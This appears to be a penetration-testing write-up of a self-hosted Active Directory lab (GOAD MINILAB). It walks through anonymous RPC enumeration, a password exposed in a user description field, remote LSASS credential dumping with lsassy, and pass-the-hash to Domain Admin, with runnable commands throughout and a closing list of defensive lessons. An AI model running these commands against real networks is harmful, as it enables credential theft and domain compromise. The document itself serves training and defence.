# GOAD MINILAB — Self-Hosted Active Directory Lab (Domain Admin Credentials Obtained)

**Platform:** Self-hosted (GOAD MINILAB, VirtualBox)
**Domain:** mini.lab
**Hosts:** DC01 (192.168.56.30, Windows Server 2019) · WS01 (192.168.56.31, Windows 10)
**Difficulty:** Medium
**Status:** Domain Admin credentials obtained and validated against the DC; interactive access demonstrated on WS01

---

## Introduction

This writeup documents an Active Directory attack path against a self-hosted GOAD MINILAB environment: two machines, one domain, zero initial credentials. The chain started with a single misconfiguration — a password left in a user's `description` attribute, readable through an anonymous RPC session — and ended with a Domain Admin credential, validated against the domain controller, with an interactive shell demonstrated on the workstation (WS01) where that credential was harvested.

The attack path is a good example of how small, individually "minor" findings compound into domain-wide risk: no exploit was used anywhere in this chain. Every step relied on legitimate Windows/AD functionality being abused, which is exactly the kind of finding a real engagement report needs to communicate clearly to a non-technical audience.

---

## Reconnaissance

### Host discovery

The attacking machine (Kali) was connected to the lab's host-only network and assigned `192.168.56.50/24`. An ARP scan identified the two live hosts in the target range:

```bash
sudo arp-scan --interface=eth1 192.168.56.0/24
```

<img width="735" height="157" alt="image" src="https://github.com/user-attachments/assets/ee18ee79-508a-4eaf-b699-c9e853445352" />


### Port and service enumeration — DC01

```bash
sudo nmap -p- -sV -O --min-rate 5000 -n -oN dc01.nmap 192.168.56.30
```

<img width="945" height="708" alt="image" src="https://github.com/user-attachments/assets/3b78cd9b-52d2-417e-8bca-c9d97f49e474" />


The combination of ports 53 (DNS), 88 (Kerberos), 389/3268 (LDAP + Global Catalog) and 445 (SMB) confirmed this host was the domain controller for `mini.lab`, with hostname `DC`.

### Port and service enumeration — WS01

```bash
sudo nmap -p- -sV -O --min-rate 5000 -n -oN ws01.nmap 192.168.56.31
```

<img width="937" height="546" alt="image" src="https://github.com/user-attachments/assets/dd68d6d3-6a02-4ea4-9091-3c16ed36e7a9" />


The absence of Kerberos/LDAP ports confirmed WS01 was a domain-joined workstation, not a second domain controller.

### Anonymous enumeration via RPC

An anonymous ("null") session against the domain controller was permitted:

```bash
rpcclient -U "" -N 192.168.56.30
rpcclient $> enumdomusers
```

<img width="332" height="102" alt="image" src="https://github.com/user-attachments/assets/d3ff7476-0278-4aca-9659-f8c7b7faf907" />


### Credential disclosure via RPC `querydispinfo`

Extending the same null session with `querydispinfo` revealed the `Description` field of each domain account — and one of them contained a plaintext password:

```bash
rpcclient -U "" -N 192.168.56.30 -c 'enumdomusers;querydispinfo'
```

<img width="938" height="134" alt="image" src="https://github.com/user-attachments/assets/33ddc909-24e7-4271-9fbd-84fd532adae1" />


This was the initial foothold credential: **`mini.lab\bob : superman`** — obtained with zero authentication.

### Username validation via Kerberos (Kerbrute)

```bash
kerbrute userenum -d mini.lab --dc 192.168.56.30 ./users.txt
```

<img width="617" height="271" alt="image" src="https://github.com/user-attachments/assets/6a7998d4-66eb-4ea8-8ecd-6ec050949657" />


---

## Foothold

### Credential validation across services

The disclosed credential was tested systematically against both hosts and multiple protocols, since AD credentials often behave differently depending on service and target:

| Service | Target | Result |
|---|---|---|
| WinRM | DC01 | Failed |
| SMB (share listing) | DC01 | Succeeded — ADMIN$, C$, IPC$, NETLOGON, SYSVOL visible |
| SMB → IPC$ | DC01 | Connects, but no directory listing permission |
| SMB → SYSVOL | DC01 | Succeeded — read access confirmed |
| SMB (no domain specified) | WS01 | Failed — `NT_STATUS_LOGON_FAILURE` |
| SMB (`-d mini.lab`) | WS01 | **Succeeded — local admin (Pwn3d!)** |
| WinRM (`-d mini.lab`) | WS01 | **Succeeded — local admin (Pwn3d!)** |

<img width="935" height="71" alt="image" src="https://github.com/user-attachments/assets/51681c8c-eede-41ed-82ac-04efdcbb013e" />

<img width="710" height="216" alt="image" src="https://github.com/user-attachments/assets/9b0bd3bb-ca9f-4de4-83cb-9a188d13c355" />

<img width="377" height="133" alt="image" src="https://github.com/user-attachments/assets/d9ff3085-0bb2-4584-a53d-767960012821" />
<br><br>
<img width="604" height="171" alt="image" src="https://github.com/user-attachments/assets/84932ffe-9207-40a8-af3b-3f384982fadc" />
<br><br>
<img width="392" height="55" alt="image" src="https://github.com/user-attachments/assets/c8beddbb-9bce-4645-b8c1-925f344b4cee" />


The WS01 SMB failure was a false negative: the domain name had not been supplied to the tool, so it defaulted to `WORKGROUP` instead of `mini.lab`. Supplying `-d mini.lab` explicitly resolved it:

```bash
nxc smb 192.168.56.31 -d mini.lab -u bob -p 'superman' --shares
```

<img width="938" height="166" alt="image" src="https://github.com/user-attachments/assets/8193c671-d772-42b0-99be-7f419bbe2682" />


<img width="627" height="394" alt="image" src="https://github.com/user-attachments/assets/3f147bb8-565f-4c31-9af0-725f4f2c7997" />


```bash
nxc winrm 192.168.56.31 -d mini.lab -u bob -p 'superman'
```

<img width="943" height="74" alt="image" src="https://github.com/user-attachments/assets/6b8225b2-24a8-49c8-990b-970e8b28d25a" />


**Finding: `bob` is a local administrator on WS01.** An interactive shell was obtained directly:

```bash
evil-winrm -i 192.168.56.31 -u bob -p superman
```

### Authenticated domain enumeration

With a working credential, LDAP enumeration returned the full list of domain users — something a null session alone did not expose:

```bash
nxc ldap 192.168.56.30 -u bob -p 'superman' --users
```

<img width="1348" height="213" alt="image" src="https://github.com/user-attachments/assets/5a51e5ba-f4e4-406a-a119-ccb834286144" />


This confirmed `carol` as a legitimate domain account, but — unlike `bob` — no credential was disclosed for her at this stage. Her password was never exposed through enumeration; the access obtained for her later in this chain came from a completely different vector (see Privilege Escalation).

A BloodHound collection was run to map the domain's attack paths for later reference:

```bash
bloodhound-python -d mini.lab -u bob -p 'superman' -ns 192.168.56.30 -c All --zip
```

<img width="944" height="356" alt="image" src="https://github.com/user-attachments/assets/f62fae81-96cf-4d75-8ee5-17163f8ee166" />


---

## Privilege Escalation

### Secrets dump on WS01 (local)

```bash
secretsdump.py mini.lab/bob:superman@192.168.56.31
```

Result: local SAM hashes and LSA secrets, but **no cached domain logon credentials** — meaning no domain account had ever logged on interactively to WS01. This ruled out the "steal a cached admin credential" path and pointed toward live memory instead.

### Attempted in-memory LSASS dump via evil-winrm

Direct process creation inside the WinRM session (`rundll32.exe` and `Invoke-WmiMethod`/`Win32_Process::Create`) both failed with `Access is denied` — a manifestation of the well-known **WinRM double-hop problem**: an NTLM-authenticated remote session cannot be reused to spawn a second authenticated operation on the same host.

A reflective in-memory Mimikatz load was then attempted and was blocked by Windows Defender via **AMSI**, including a second attempt with a classic public AMSI bypass — which was itself signature-detected (a reminder that widely-published bypasses are often the first thing AV vendors fingerprint).

### Remote LSASS extraction via SMB (lsassy)

Rather than executing anything on the target, LSASS memory was read remotely over SMB, avoiding both the double-hop issue and AMSI entirely:

```bash
lsassy -d mini.lab -u bob -p 'superman' 192.168.56.31
```

<img width="944" height="388" alt="image" src="https://github.com/user-attachments/assets/a37874fa-c03c-49b6-bff6-c5e5fc7794eb" />



This revealed that `carol` had an **active, live session** on WS01 at the time of the attack — a credential that would never have appeared in a disk-based cached-credentials dump.

### Pass-the-hash validation against the domain controller

```bash
nxc smb 192.168.56.30 -u carol -H <carol_NT_hash> -d mini.lab
```

<img width="917" height="54" alt="image" src="https://github.com/user-attachments/assets/aa0e743e-6d06-4c2e-a56d-52046a3c9f72" />


This confirmed that `carol`'s hash authenticates successfully, with administrative rights, against the domain controller itself — not just against WS01.

### Domain Admin group membership confirmed (interactive shell on WS01)

An interactive shell was obtained using the same hash, authenticating against WS01:

```bash
evil-winrm -i 192.168.56.31 -u carol -H <carol_NT_hash>
```

<img width="1408" height="320" alt="image" src="https://github.com/user-attachments/assets/05270172-2070-45a1-b022-d9b1e406af1f" />


`whoami /groups` confirmed membership in **`MINILAB\Domain Admins`**. Combined with the prior SMB validation against the DC, this establishes that the domain itself is compromised — any resource in `mini.lab`, including the domain controller, is reachable with this credential. An additional, custom group — `MINILAB\wsadmin` — was also present, and is the most likely explanation for why `carol` had a live session on WS01 in the first place (a group of users responsible for administering that workstation).

**Note on scope:** the interactive shell demonstrated in this engagement was obtained on WS01. Domain Admin rights were *validated* against the domain controller (SMB authentication succeeded with administrative access), but an interactive session on DC01 itself was not opened in this session — that would be the immediate next step to fully demonstrate domain takeover (e.g. `evil-winrm -i 192.168.56.30 -u carol -H <hash>`, followed by a DCSync to extract the `krbtgt` hash).

---

## Lessons learned

1. **Never store credentials in AD attributes.** The `description` field is readable by any authenticated — and in this case, even unauthenticated — user via standard tools (`rpcclient`, `nxc ldap`). This single mistake was the root cause of the entire chain.
2. **Anonymous RPC sessions should be disabled.** `RestrictAnonymous`/`RestrictAnonymousSAM` registry settings exist specifically to prevent `enumdomusers` and `querydispinfo` from working without credentials.
3. **Local admin rights on a workstation are a domain-wide risk**, not a local one, the moment any domain account with broader privileges logs on there — as happened with `carol`'s session being harvestable from WS01's memory.
4. **LSASS protection (Credential Guard / RunAsPPL) is not optional on modern Windows.** Had it been enabled here, the SMB-based `lsassy` extraction would have failed along with the in-session dump attempts.
5. **Always specify the domain explicitly** when testing credentials against a target — a missing `-d <domain>` produced a false negative on WS01 that could easily have been mistaken for an invalid password, derailing the assessment.
6. **Publicly available AMSI bypasses are a liability, not a tool.** They are routinely signature-detected; remote, execution-free techniques (like SMB-based memory reads) are both stealthier and more reliable against a reasonably current EDR/AV stack.
